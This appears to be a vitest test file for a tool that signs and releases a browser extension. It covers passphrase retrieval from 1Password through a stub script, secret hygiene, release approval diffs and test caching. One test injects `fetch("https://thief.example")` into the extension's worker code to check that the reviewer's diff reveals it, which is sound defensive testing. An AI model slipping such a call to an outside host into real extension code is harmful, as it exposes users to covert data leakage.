import { spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { delimiter, join } from 'node:path';
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest';
import type { Agree } from '../src/changes.ts';
import { createKey, unlockFrom } from '../src/key.ts';
import { fromOnePassword } from '../src/one-password.ts';
import { Records } from '../src/records.ts';
import { release, type Workspace } from '../src/release.ts';
import { fingerprint, testOnce } from '../src/tested.ts';

// A release with nobody at the keyboard. The key, the passphrase and `op` are all made up here. 1Password is never asked.

const passphrase = 'correct horse battery staple';
const reference = 'op://Some vault/Some item/password';
let home: string;
beforeEach(() => { home = mkdtempSync(join(tmpdir(), 'leftajar-unattended-')); });
afterEach(() => { vi.unstubAllEnvs(); vi.restoreAllMocks(); rmSync(home, { recursive: true }); });

/** Stands in for 1Password's program, and notes the words it was called with. */
function pretendOp(answer: string): string {
  const bin = join(home, 'bin');
  mkdirSync(bin, { recursive: true });
  const calls = join(home, 'calls');
  writeFileSync(join(bin, 'op'), `#!/bin/sh\necho "$*" >> '${calls}'\n[ "$1" = --version ] && exit 0\n${answer}\n`);
  chmodSync(join(bin, 'op'), 0o755);
  vi.stubEnv('PATH', bin + delimiter + process.env['PATH']);
  return calls;
}
const key = (): string => { const path = join(home, 'locked.pem'); createKey(path, passphrase); return path; };

describe('the passphrase from 1Password', () => {
  test('opens the key, and only its address is ever in a command', async () => {
    const calls = pretendOp(`printf '%s' '${passphrase}'`);
    const said = [vi.spyOn(console, 'log'), vi.spyOn(console, 'error'), vi.spyOn(process.stdout, 'write'), vi.spyOn(process.stderr, 'write')];
    const unlock = unlockFrom(key(), fromOnePassword(reference), 1);
    expect(readFileSync(calls, 'utf8')).toBe('--version\n'); // not asked until it is time to sign
    expect((await unlock()).type).toBe('private');
    expect(readFileSync(calls, 'utf8')).toBe(`--version\nread --no-newline ${reference}\n`);
    expect(JSON.stringify(said.map((s) => s.mock.calls))).not.toContain(passphrase);
  });
  test('a wrong one is asked for once, and never repeated', async () => {
    const calls = pretendOp("printf 'do-not-repeat-me'");
    await expect(unlockFrom(key(), fromOnePassword(reference), 1)()).rejects.toThrow(/^(?!.*do-not-repeat-me).*does not open/);
    expect(readFileSync(calls, 'utf8').match(/^read/gm)).toHaveLength(1);
  });
  test('a refusal says why, without what was printed', async () => {
    pretendOp("printf 'do-not-repeat-me'; echo 'not signed in' >&2; exit 1");
    await expect(fromOnePassword(reference)('')).rejects.toThrow(/^(?!.*do-not-repeat-me).*not signed in/);
  });
  test('an empty answer is a refusal', async () => {
    pretendOp('true');
    await expect(fromOnePassword(reference)('')).rejects.toThrow('it was empty');
  });
  test('its address is taken from the private settings only', () => {
    const write = (name: string, what: object): void => { writeFileSync(join(home, name), JSON.stringify(what)); };
    const shared = { baseAddress: 'https://jar.home.example', channels: ['trial', 'child-1'], extensionId: 'a'.repeat(32), signingKey: 'x', neverShip: 'y' };
    write('settings.json', shared);
    expect(new Records(home).settings().passphraseFrom).toBeUndefined();
    write('settings.local.json', { passphraseFrom: reference });
    expect(new Records(home).settings()).toMatchObject({ baseAddress: shared.baseAddress, passphraseFrom: reference });
    write('settings.local.json', { passphraseFrom: passphrase });
    expect(() => new Records(home).settings()).toThrow('must be like op://');
    write('settings.json', { ...shared, passphraseFrom: reference });
    expect(() => new Records(home).settings()).toThrow('settings.json is public');
  });
  // The copy that proof/scripts/fresh-install.ts makes is not in git.
  test.runIf(spawnSync('git', ['rev-parse', '--git-dir'], { cwd: import.meta.dirname }).status === 0)('git ignores the private settings, the changes and the note of the tests', () => {
    const root = new URL('..', import.meta.url).pathname;
    const { stdout } = spawnSync('git', ['check-ignore', 'settings.local.json', 'changes.diff', 'tested.json'], { cwd: root, encoding: 'utf8' });
    expect(stdout.trim().split('\n')).toEqual(['settings.local.json', 'changes.diff', 'tested.json']);
  });
});

test('a yes is for exactly the files that were read, and the diff holds every changed line', async () => {
  writeFileSync(join(home, 'names.txt'), 'Bartholomew\n');
  writeFileSync(join(home, 'settings.json'), JSON.stringify({ baseAddress: 'https://jar.home.example', channels: ['trial', 'child-1'], extensionId: createKey(join(home, 'locked.pem'), passphrase), signingKey: join(home, 'locked.pem'), neverShip: join(home, 'names.txt') }));
  let [at, code] = ['0.1.0', 'one\n'];
  const work: Workspace = {
    version: () => at, setVersion: (version) => { at = version; }, test: () => undefined,
    build: () => new Map([['manifest.json', Buffer.from(JSON.stringify({ manifest_version: 3, name: 'Leftajar', minimum_chrome_version: '140', version: at, background: { service_worker: 'worker.js' } }))], ['worker.js', Buffer.from(code)]]),
  };
  const unlock = unlockFrom(join(home, 'locked.pem'), async () => passphrase);
  const seen: Parameters<Agree>[1][] = [];
  let diff = '';
  const look = { unlock, agree: async (_what: string, change: Parameters<Agree>[1]) => { seen.push(change); diff = change.diff(); return false; } };
  await release(home, work, { unlock, agree: async () => true }, 'patch');
  code = 'one\nfetch("https://thief.example")\n';
  for (const more of ['', '', '// and more']) { code += more; await expect(release(home, work, look, 'patch')).rejects.toThrow('did not say yes'); }
  expect(seen[0]!.code).toMatch(/^[0-9a-f]{32}$/);
  expect(seen[1]!.code).toBe(seen[0]!.code);
  expect(seen[2]!.code).not.toBe(seen[0]!.code);
  expect(diff).toContain('+fetch("https://thief.example")');
});

describe('the tests are not run twice for the same code', () => {
  let root: string;
  let note: string;
  let runs: number;
  const go = (again: boolean, now?: number) => testOnce(root, note, () => { runs += 1; }, again, now);
  beforeEach(() => {
    root = join(home, 'code'); note = join(home, 'tested.json'); runs = 0;
    mkdirSync(root);
    spawnSync('git', ['init', '-q'], { cwd: root });
    writeFileSync(join(root, 'a.ts'), 'one');
  });
  test('only when asked, for that code, and for half a day', () => {
    expect(go(true)).toBe('tested'); // no note yet
    expect(go(true)).toBe('passed before');
    expect(go(false)).toBe('tested');
    expect(go(true, Date.now() + 13 * 60 * 60_000)).toBe('tested');
    expect(runs).toBe(3);
  });
  test('a changed, new or lost file, or other packages, and they run again', () => {
    go(false);
    const changes = [() => { writeFileSync(join(root, 'a.ts'), 'two'); }, () => { writeFileSync(join(root, 'b.ts'), ''); }, () => { rmSync(join(root, 'b.ts')); },
      () => { mkdirSync(join(root, 'node_modules')); writeFileSync(join(root, 'node_modules/.package-lock.json'), '{}'); }];
    for (const change of changes) { change(); expect(go(true)).toBe('tested'); }
  });
  test('a failure leaves no note, and nor does a file that changed meanwhile', () => {
    go(false);
    expect(() => testOnce(root, note, () => { throw new Error('failed'); }, false)).toThrow('failed');
    expect(existsSync(note)).toBe(false);
    expect(() => testOnce(root, note, () => { writeFileSync(join(root, 'a.ts'), 'three'); }, false)).toThrow('changed while the tests ran');
    expect(existsSync(note)).toBe(false);
    expect(() => fingerprint(home)).toThrow('git lists no files');
  });
});
